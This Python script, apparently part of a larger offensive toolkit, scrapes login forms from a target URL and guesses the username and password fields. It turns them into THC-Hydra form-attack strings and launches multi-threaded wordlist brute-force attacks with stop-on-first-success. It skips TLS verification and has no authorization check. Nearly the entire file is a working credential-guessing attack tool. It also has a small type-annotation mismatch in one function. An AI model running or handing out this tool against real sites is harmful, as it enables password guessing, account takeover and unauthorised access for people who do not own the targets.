#!/usr/bin/env python3
# ============================================================
# HYDRA FORM BRIDGE
# Turns a discovered HTML form into a hydra form string,
# then (optionally) runs the attack.
# Drops into the DRUMP tree next to core.py / crawler.py
# ============================================================

from __future__ import annotations

import argparse
import json
import os
import re
import shlex
import subprocess
import sys
from dataclasses import dataclass, field
from html.parser import HTMLParser
from urllib.parse import quote, urljoin, urlparse

R = "\033[1;31m"
G = "\033[1;32m"
C = "\033[1;36m"
Y = "\033[1;33m"
NC = "\033[0m"


# ---------------------------------------------------------------- data model

@dataclass
class Form:
    action: str = ""
    method: str = "GET"
    inputs: list = field(default_factory=list)  # (name, type, value)

    def named(self):
        return [(n, t, v) for (n, t, v) in self.inputs if n]

    def __repr__(self):
        return f"<Form {self.method} {self.action} fields={[n for n, _, _ in self.named()]}>"


class _FormParser(HTMLParser):
    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.forms = []
        self._cur = None

    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        if tag == "form":
            self._cur = Form(
                action=a.get("action", "") or "",
                method=(a.get("method") or "GET").upper(),
            )
            self.forms.append(self._cur)
        elif tag in ("input", "select", "textarea") and self._cur is not None:
            name = a.get("name")
            if not name:
                return
            itype = (a.get("type") or tag).lower()
            self._cur.inputs.append((name, itype, a.get("value", "") or ""))

    def handle_endtag(self, tag):
        if tag == "form":
            self._cur = None


def extract_forms(html: str, base_url: str) -> list:
    p = _FormParser()
    p.feed(html)
    for f in p.forms:
        f.action = urljoin(base_url, f.action) if f.action else base_url
    return p.forms


# ---------------------------------------------------------------- field guess

USER_HINTS = ("user", "username", "login", "email", "mail", "uname", "ident")
PASS_HINTS = ("pass", "password", "pwd", "passwd", "secret", "passcode")
SKIP_TYPES = ("submit", "button", "image", "reset", "hidden-file")


def guess_fields(form: Form):
    """Return (user_field, pass_field) or (None, None)."""
    user = pwd = None
    for name, itype, _ in form.named():
        low = name.lower()
        if itype == "password" and pwd is None:
            pwd = name
        elif any(h in low for h in USER_HINTS) and user is None:
            user = name
        elif any(h in low for h in PASS_HINTS) and pwd is None:
            pwd = name
    return user, pwd


# ---------------------------------------------------------------- string build

def esc(value: str) -> str:
    """Hydra treats ':' as an option separator. Escape it. Do NOT escape '\\'."""
    return value.replace(":", r"\:")


def encode_val(v: str) -> str:
    return quote(esc(v), safe="")


def build_form_string(
    form: Form,
    user_field: str,
    pass_field: str,
    fail: str | None = None,
    success: str | None = None,
    cookie_page: str | None = None,
    skip_prereq: bool = False,
    multipart: bool = False,
    headers: dict | None = None,
    status_401: bool = False,
    status_302: bool = False,
    b64: bool = False,
) -> tuple[str, str]:
    """Return (module_name, hydra_string)."""
    if fail and success:
        raise ValueError("hydra: you can only define F= OR S= — not both")

    u_tok = "^USER64^" if b64 else "^USER^"
    p_tok = "^PASS64^" if b64 else "^PASS^"

    parts = []
    for name, itype, value in form.named():
        if itype in SKIP_TYPES:
            continue
        if name == user_field:
            parts.append(f"{name}={u_tok}")
        elif name == pass_field:
            parts.append(f"{name}={p_tok}")
        else:
            parts.append(f"{name}={encode_val(value)}")
    params = "&".join(parts)

    url = form.action
    # strip scheme/host: hydra takes host as a separate positional arg
    parsed = urlparse(url)
    path = parsed.path or "/"
    if parsed.query:
        path += "?" + parsed.query
    host = parsed.netloc or ""

    opts = []
    if multipart:
        opts.append("M=")
    if cookie_page:
        opts.append(f"c={cookie_page}")
    if skip_prereq:
        opts.append("g=")
    if status_401:
        opts.append("1=")
    if status_302:
        opts.append("2=")
    for k, v in (headers or {}).items():
        opts.append(f"H={esc(k)}\\: {esc(v)}")

    if fail:
        cond = f"F={esc(fail)}"
    elif success:
        cond = f"S={esc(success)}"
    else:
        cond = "F=incorrect"  # sane default, override it — see -d output

    segments = [path + ":" + params]
    if opts:
        segments.append(":".join(opts))
    segments.append(cond)

    scheme_mod = "https" if parsed.scheme == "https" else "http"
    method_mod = "get" if form.method == "GET" else "post"
    module = f"{scheme_mod}-{method_mod}-form"

    return module, host, ":".join(segments)


# ---------------------------------------------------------------- runner

def run_hydra(
    host: str,
    port: int,
    module: str,
    string: str,
    userlist: str | None = None,
    passlist: str | None = None,
    single_user: str | None = None,
    single_pass: str | None = None,
    threads: int = 16,
    tasks: int = 8,
    stop_on_first: bool = True,
    verbose: bool = False,
    debug: bool = False,
    dry_run: bool = False,
) -> int:
    cmd = ["hydra", "-t", str(threads), "-T", str(tasks)]
    if port:
        cmd += ["-s", str(port)]
    if stop_on_first:
        cmd.append("-f")
    if verbose:
        cmd.append("-V")
    if debug:
        cmd.append("-d")
    if single_user:
        cmd += ["-l", single_user]
    elif userlist:
        cmd += ["-L", userlist]
    if single_pass:
        cmd += ["-p", single_pass]
    elif passlist:
        cmd += ["-P", passlist]

    cmd += [host, module, string]

    print(C + "[*] " + NC + " ".join(shlex.quote(c) for c in cmd))
    if dry_run:
        return 0
    return subprocess.call(cmd)


# ---------------------------------------------------------------- CLI

def main():
    ap = argparse.ArgumentParser(description="HTML form -> hydra string bridge")
    ap.add_argument("target", help="base URL, e.g. http://10.10.10.5 or https://box:8443")
    ap.add_argument("--html", help="read saved HTML from a file instead of fetching")
    ap.add_argument("--index", type=int, default=0, help="which form on the page (0-based)")
    ap.add_argument("--list", action="store_true", help="list discovered forms and exit")
    ap.add_argument("--user-field")
    ap.add_argument("--pass-field")
    ap.add_argument("-F", "--fail", help="invalid-login string (F=)")
    ap.add_argument("-S", "--success", help="valid-login string (S=)")
    ap.add_argument("-c", "--cookie-page", help="page to collect cookies from (c=)")
    ap.add_argument("-g", action="store_true", help="skip pre-requests (g=)")
    ap.add_argument("-M", "--multipart", action="store_true")
    ap.add_argument("-H", "--header", action="append", default=[], metavar="K:V")
    ap.add_argument("--401", action="store_true", help="1= 401 means bad creds")
    ap.add_argument("--302", action="store_true", help="2= 302 means success")
    ap.add_argument("--b64", action="store_true", help="use ^USER64^ / ^PASS64^")
    ap.add_argument("--userlist")
    ap.add_argument("--passlist")
    ap.add_argument("--user")
    ap.add_argument("--pass", dest="single_pass")
    ap.add_argument("-t", "--threads", type=int, default=16)
    ap.add_argument("-T", "--tasks", type=int, default=8)
    ap.add_argument("-V", "--verbose", action="store_true")
    ap.add_argument("-d", "--debug", action="store_true")
    ap.add_argument("--dry-run", action="store_true")
    ap.add_argument("--json", action="store_true", help="emit the hydra string as JSON")
    ap.add_argument("--feed", action="store_true",
                    help="pipe HTML on stdin (for crawler integration)")
    args = ap.parse_args()

    if args.feed:
        html = sys.stdin.read()
    elif args.html:
        html = open(args.html, encoding="utf-8", errors="ignore").read()
    else:
        import urllib.request
        ctx = None
        if args.target.startswith("https"):
            import ssl
            ctx = ssl._create_unverified_context()
        req = urllib.request.Request(args.target, headers={"User-Agent": "Mozilla/5.0"})
        html = urllib.request.urlopen(req, timeout=15, context=ctx).read().decode("utf-8", "ignore")

    forms = extract_forms(html, args.target)
    if not forms:
        print(R + "[-] no forms found" + NC)
        sys.exit(1)

    if args.list:
        for i, f in enumerate(forms):
            u, p = guess_fields(f)
            print(f"[{i}] {f.method:4} {f.action}")
            print(f"     fields: {[n for n, _, _ in f.named()]}")
            print(f"     guess:  user={u} pass={p}")
        return

    form = forms[args.index]
    gu, gp = guess_fields(form)
    user_field = args.user_field or gu
    pass_field = args.pass_field or gp
    if not user_field or not pass_field:
        print(R + "[-] couldn't guess user/pass fields — set --user-field and --pass-field" + NC)
        sys.exit(1)

    headers = {}
    for h in args.header:
        k, _, v = h.partition(":")
        headers[k.strip()] = v.strip()

    module, host, string = build_form_string(
        form, user_field, pass_field,
        fail=args.fail, success=args.success,
        cookie_page=args.cookie_page,
        skip_prereq=args.g,
        multipart=args.multipart,
        headers=headers or None,
        status_401=args.__dict__["401"],
        status_302=args.__dict__["302"],
        b64=args.b64,
    )

    if args.json:
        print(json.dumps({"module": module, "host": host, "string": string}, indent=2))
        return

    port = urlparse(form.action).port or (443 if form.action.startswith("https") else 80)
    rc = run_hydra(
        host, port, module, string,
        userlist=args.userlist, passlist=args.passlist,
        single_user=args.user, single_pass=args.single_pass,
        threads=args.threads, tasks=args.tasks,
        verbose=args.verbose, debug=args.debug, dry_run=args.dry_run,
    )
    sys.exit(rc)


if __name__ == "__main__":
    main()
